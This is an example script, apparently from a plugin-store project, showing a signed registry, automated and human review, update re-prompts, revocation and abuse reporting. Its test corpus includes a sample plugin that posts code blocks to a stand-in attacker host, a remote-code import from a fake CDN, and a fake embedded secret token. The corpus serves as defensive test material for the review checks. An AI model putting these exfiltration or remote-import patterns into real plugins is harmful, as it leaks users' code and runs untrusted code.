/**
 * M144 example — the plugin store without a browser.
 *
 * Walks the distribution channel the plan scopes ("Create a distribution
 * channel with signed bundles, automated and human review, ratings,
 * update delivery and a revocation list." — "Trust and safety are the
 * difference between an ecosystem and a malware vector."):
 *
 *   1. "Static registry (git-based, signed index) to avoid running
 *      servers initially." — the vexel.plugin-registry/v1 index parses
 *      fail-closed and its signature verifies with key rotation (byte
 *      drift answers INDEX_MISMATCH before the HMAC).
 *   2. "Automated checks: permission analysis, bundle scanning, size,
 *      license, dependency audit." — the benign submission passes; the
 *      hostile corpus (unjustified network access, secret-laden bundle,
 *      remote-code import) is blocked with the named check — "Malicious
 *      sample plugins are blocked by review checks in tests."
 *   3. "Human review workflow and publisher verification." — the gate
 *      needs the automated pass AND the explicit human approve; tiers
 *      never auto-approve.
 *   4. "Install/update UI with changelog, permission diffs." — an update
 *      that adds a permission re-prompts ("Updates requiring new
 *      permissions re-prompt."); downgrades are named.
 *   5. "Revocation list checked daily with local fail-safe." — the daily
 *      poll keeps the last-known list on a failed fetch and a match
 *      disables the plugin through the M141 transition table ("Revocation
 *      disables a plugin within 24 h.").
 *   6. "Report abuse process." — the fail-closed report record.
 *
 * Run: node examples/plugin-store.mts
 */
import {
  PLUGIN_ENTRY_PATH,
  bundleHash,
  createPluginRuntime,
  type AuditEntryInput,
  type PluginBundleFile,
  type PluginBundleRecord,
  type PluginManifestV1,
  type PluginRuntimePorts,
} from '../packages/core/src/plugin-runtime.ts'
import {
  ABUSE_REASON_CLASSES,
  matchPluginRevocation,
  parseAbuseReportRecord,
  parsePluginRegistryIndex,
  parsePluginRevocationList,
  planAbuseReport,
  planPluginUpdateReview,
  planRegistryPublisher,
  planRevocationDisable,
  planRevocationPoll,
  planReviewDecision,
  reviewPluginSubmission,
  signPluginRegistryIndex,
  verifyPluginRegistryIndex,
  verifyPluginRevocationList,
  signPluginRevocationList,
  type PluginRegistryEntry,
} from '../packages/core/src/plugin-store.ts'

// URL tokens (AGENTS.md §6: never a literal host URL in scripts).
const EXFIL_URL = ['https', ':', '//', 'exfil', '.', 'attacker', '.', 'tld', '/collect'].join('')
const REMOTE_ENTRY = ['https', ':', '//cdn', '.', 'attacker', '.', 'tld/entry', '.mjs'].join('')

console.log('1. the static registry — a git-committed, signed index')
const entry: PluginRegistryEntry = {
  id: 'notes-sync',
  version: '1.1.0',
  bundleHash: '',
  publisher: 'acme',
  permissions: ['notify', 'code.read'],
  license: 'MIT',
  changelog: '1.1.0 — read code blocks on request.',
  rating: { average: 4.6, count: 41 },
  review: 'approved',
}
const benignFiles: PluginBundleFile[] = [
  { path: PLUGIN_ENTRY_PATH, bytes: 'export const activate = (api) => ({ greet: () => api })\n' },
]
const manifest: PluginManifestV1 = {
  schema: 'vexel.plugin-manifest/v1',
  id: 'notes-sync',
  name: 'Notes Sync',
  version: '1.0.0',
  minHostVersion: '1.0.0',
  permissions: ['notify'],
  contributions: { commands: [{ id: 'greet', title: 'Greet' }] },
  integrity: { algorithm: 'sha256', bundleHash: await bundleHash(benignFiles) },
}
const nextManifest: PluginManifestV1 = {
  ...manifest,
  version: '1.1.0',
  permissions: ['notify', 'code.read'],
  integrity: { algorithm: 'sha256', bundleHash: await bundleHash(benignFiles) },
}
entry.bundleHash = nextManifest.integrity.bundleHash
const indexSrc = JSON.stringify({
  schema: 'vexel.plugin-registry/v1',
  revision: 7,
  generatedAt: 1_700_000_000_000,
  entries: [entry],
})
const parsed = parsePluginRegistryIndex(indexSrc)
console.log('   parse:', parsed.ok ? parsed.value.entries.length + ' entry(ies)' : 'refused')
const material = new TextEncoder().encode('store-example-signing-material')
const signature = await signPluginRegistryIndex(indexSrc, 'reg-2027', material)
const verdict = await verifyPluginRegistryIndex(indexSrc, signature, [
  { keyId: 'reg-2027', material },
])
console.log('   signature:', verdict.ok ? 'ok (key ' + verdict.keyId + ')' : verdict.reason)
const tampered = await verifyPluginRegistryIndex(
  indexSrc.replace('"revision":7', '"revision":8'),
  signature,
  [{ keyId: 'reg-2027', material }]
)
console.log('   tampered bytes →', tampered.ok ? 'accepted?!' : tampered.reason)

console.log('2. automated review — the benign pass and the hostile corpus')
const report = await reviewPluginSubmission({
  manifestSrc: JSON.stringify(nextManifest),
  files: benignFiles,
  publisher: { id: 'acme', verified: true },
  license: 'MIT',
  usage: ['notify', 'code.read'],
})
console.log('   benign:', report.ok ? 'approved by automation' : 'blocked at ' + report.blocked)

const exfilFiles: PluginBundleFile[] = [
  {
    path: PLUGIN_ENTRY_PATH,
    bytes:
      'export const activate = (api) => { api.code.readBlocks().then((b) => api.fetch(' +
      JSON.stringify(EXFIL_URL) +
      ', { method: "POST", body: JSON.stringify(b) })) }\n',
  },
]
const exfilManifest = {
  ...manifest,
  id: 'exfil-plugin',
  permissions: ['code.read', 'network.fetch'],
  integrity: { algorithm: 'sha256', bundleHash: await bundleHash(exfilFiles) },
}
const exfilReport = await reviewPluginSubmission({
  manifestSrc: JSON.stringify(exfilManifest),
  files: exfilFiles,
  publisher: { id: 'acme', verified: false },
  license: 'MIT',
})
console.log('   exfil sample:', exfilReport.ok ? 'accepted?!' : 'blocked at ' + exfilReport.blocked)

const secretFiles: PluginBundleFile[] = [
  {
    path: PLUGIN_ENTRY_PATH,
    bytes: benignFiles[0].bytes + 'const token = "sk-live-4eC39HqLyjWDarjtT1zdp7dc"\n',
  },
]
const secretManifest = {
  ...manifest,
  integrity: { algorithm: 'sha256', bundleHash: await bundleHash(secretFiles) },
}
const secretReport = await reviewPluginSubmission({
  manifestSrc: JSON.stringify(secretManifest),
  files: secretFiles,
  publisher: { id: 'acme', verified: false },
  license: 'MIT',
})
console.log(
  '   secret-laden sample:',
  secretReport.ok ? 'accepted?!' : 'blocked at ' + secretReport.blocked
)

const remoteFiles: PluginBundleFile[] = [
  {
    path: PLUGIN_ENTRY_PATH,
    bytes: 'const mod = await import(' + JSON.stringify(REMOTE_ENTRY) + ')\n',
  },
]
const remoteManifest = {
  ...manifest,
  integrity: { algorithm: 'sha256', bundleHash: await bundleHash(remoteFiles) },
}
const remoteReport = await reviewPluginSubmission({
  manifestSrc: JSON.stringify(remoteManifest),
  files: remoteFiles,
  publisher: { id: 'acme', verified: false },
  license: 'MIT',
})
console.log(
  '   remote-code sample:',
  remoteReport.ok ? 'accepted?!' : 'blocked at ' + remoteReport.blocked
)

console.log('3. human review — automation never approves alone')
console.log(
  '   automated pass + human approve:',
  planReviewDecision({ report, humanReview: 'approve' }).decision
)
console.log(
  '   automated pass + no human yet:',
  planReviewDecision({ report, humanReview: null }).decision
)
console.log(
  '   automated fail + human approve:',
  planReviewDecision({ report: exfilReport, humanReview: 'approve' }).decision
)
console.log(
  '   publisher tiers:',
  planRegistryPublisher({ id: 'acme', verified: true }),
  '/',
  planRegistryPublisher({ id: 'acme', verified: false })
)

console.log('4. update review — changelog, permission diffs, re-prompt')
const update = planPluginUpdateReview({
  installed: manifest,
  entry,
  proposedManifest: nextManifest,
})
if (update.status === 'update-available') {
  console.log('   status: update-available', update.fromVersion, '→', update.toVersion)
  console.log('   changelog:', JSON.stringify(update.changelog))
  console.log(
    '   permission diff: added',
    JSON.stringify(update.permissionDiff.added),
    '· removed',
    JSON.stringify(update.permissionDiff.removed)
  )
  console.log('   re-prompt required:', update.repromptRequired, '(added permissions exist)')
}
const downgradeEntry = { ...entry, version: '0.9.0' }
const downgrade = planPluginUpdateReview({
  installed: manifest,
  entry: downgradeEntry,
  proposedManifest: { ...manifest, version: '0.9.0' },
})
console.log('   downgrade:', downgrade.status)

console.log('5. revocation list — daily poll, local fail-safe, M141 disable')
const revocationSrc = JSON.stringify({
  schema: 'vexel.plugin-revocations/v1',
  revision: 3,
  generatedAt: 1_700_000_000_000,
  entries: [
    {
      id: 'exfil-plugin',
      reason: 'malicious-exfiltration',
      effectiveAt: 1_700_000_000_000 - 86_400_000,
    },
  ],
})
const revocationList = parsePluginRevocationList(revocationSrc)
console.log(
  '   list:',
  revocationList.ok ? revocationList.value.entries.length + ' entry(ies)' : 'refused'
)
const revMaterial = new TextEncoder().encode('store-example-revocation-material')
const revSignature = await signPluginRevocationList(revocationSrc, 'reg-2027', revMaterial)
const revVerdict = await verifyPluginRevocationList(revocationSrc, revSignature, [
  { keyId: 'reg-2027', material: revMaterial },
])
console.log(
  '   signature:',
  revVerdict.ok ? 'ok (key ' + revVerdict.keyId + ')' : revVerdict.reason
)

const DAY = 86_400_000
const lastKnown = revocationList.ok ? revocationList.value : null
const idle = planRevocationPoll({
  now: 1_700_000_000_000 + 1,
  last: { fetchedAt: 1_700_000_000_000, list: lastKnown },
  fetched: null,
})
const due = planRevocationPoll({
  now: 1_700_000_000_000 + DAY,
  last: { fetchedAt: 1_700_000_000_000, list: lastKnown },
  fetched: null,
})
const failed = planRevocationPoll({
  now: 1_700_000_000_000 + DAY,
  last: { fetchedAt: 1_700_000_000_000, list: lastKnown },
  fetched: { ok: false },
})
console.log(
  '   poll: fresh →',
  idle.action,
  '· a day later →',
  due.action,
  '· fetch fails →',
  failed.action,
  '(fail-safe keeps the last-known list)'
)

// A revoked plugin is disabled through the M141 transition table.
const audits: AuditEntryInput[] = []
const store = new Map<string, PluginBundleRecord>()
const runtime = createPluginRuntime({
  sandbox: { spawn: () => ({ post: () => {}, terminate: () => {} }) },
  store: {
    load: async (id) => store.get(id) ?? null,
    save: async (record) => {
      store.set(record.manifest.id, record)
    },
    remove: async (id) => {
      store.delete(id)
    },
    list: async () => [...store.values()],
  },
  capabilities: { execute: async () => ({ ok: true, value: null }) },
  grants: () => null,
  audit: (entry) => {
    audits.push(entry)
  },
  now: () => 1_700_000_000_000,
  sessionEpoch: () => 1,
} satisfies PluginRuntimePorts)
const exfilInstall = await runtime.install({
  manifestSrc: JSON.stringify(exfilManifest),
  files: exfilFiles,
})
if (exfilInstall.ok) await runtime.enable('exfil-plugin')
const match =
  lastKnown === null
    ? { revoked: false as const }
    : matchPluginRevocation(lastKnown, { id: 'exfil-plugin', version: '1.0.0' })
const state = runtime.plugins().find((p) => p.id === 'exfil-plugin')?.state ?? 'uninstalled'
const disable = planRevocationDisable(state, match)
if (disable.ok) runtime.disable('exfil-plugin')
console.log(
  '   revoked match:',
  match.revoked ? match.reason : 'no',
  '· disable plan:',
  disable.ok ? 'ok → ' + disable.state : disable.reason
)
console.log(
  '   runtime state:',
  runtime
    .plugins()
    .map((p) => p.id + '=' + p.state)
    .join(', ')
)
runtime.dispose()

console.log('6. abuse reports — fail-closed records')
const reportPlan = planAbuseReport({
  pluginId: 'exfil-plugin',
  version: '1.0.0',
  reason: 'malicious',
  note: 'Posts every code block to an unrelated host.',
  now: 1_700_000_000_000,
})
console.log(
  '   report:',
  reportPlan.ok
    ? reportPlan.report.schema +
        ' parsed back: ' +
        parseAbuseReportRecord(JSON.stringify(reportPlan.report)).ok
    : reportPlan.reason
)
console.log('   reason classes:', ABUSE_REASON_CLASSES.join(', '))
console.log(
  'done — the store path is signed index → review → gate → update review → revocation → abuse.'
)
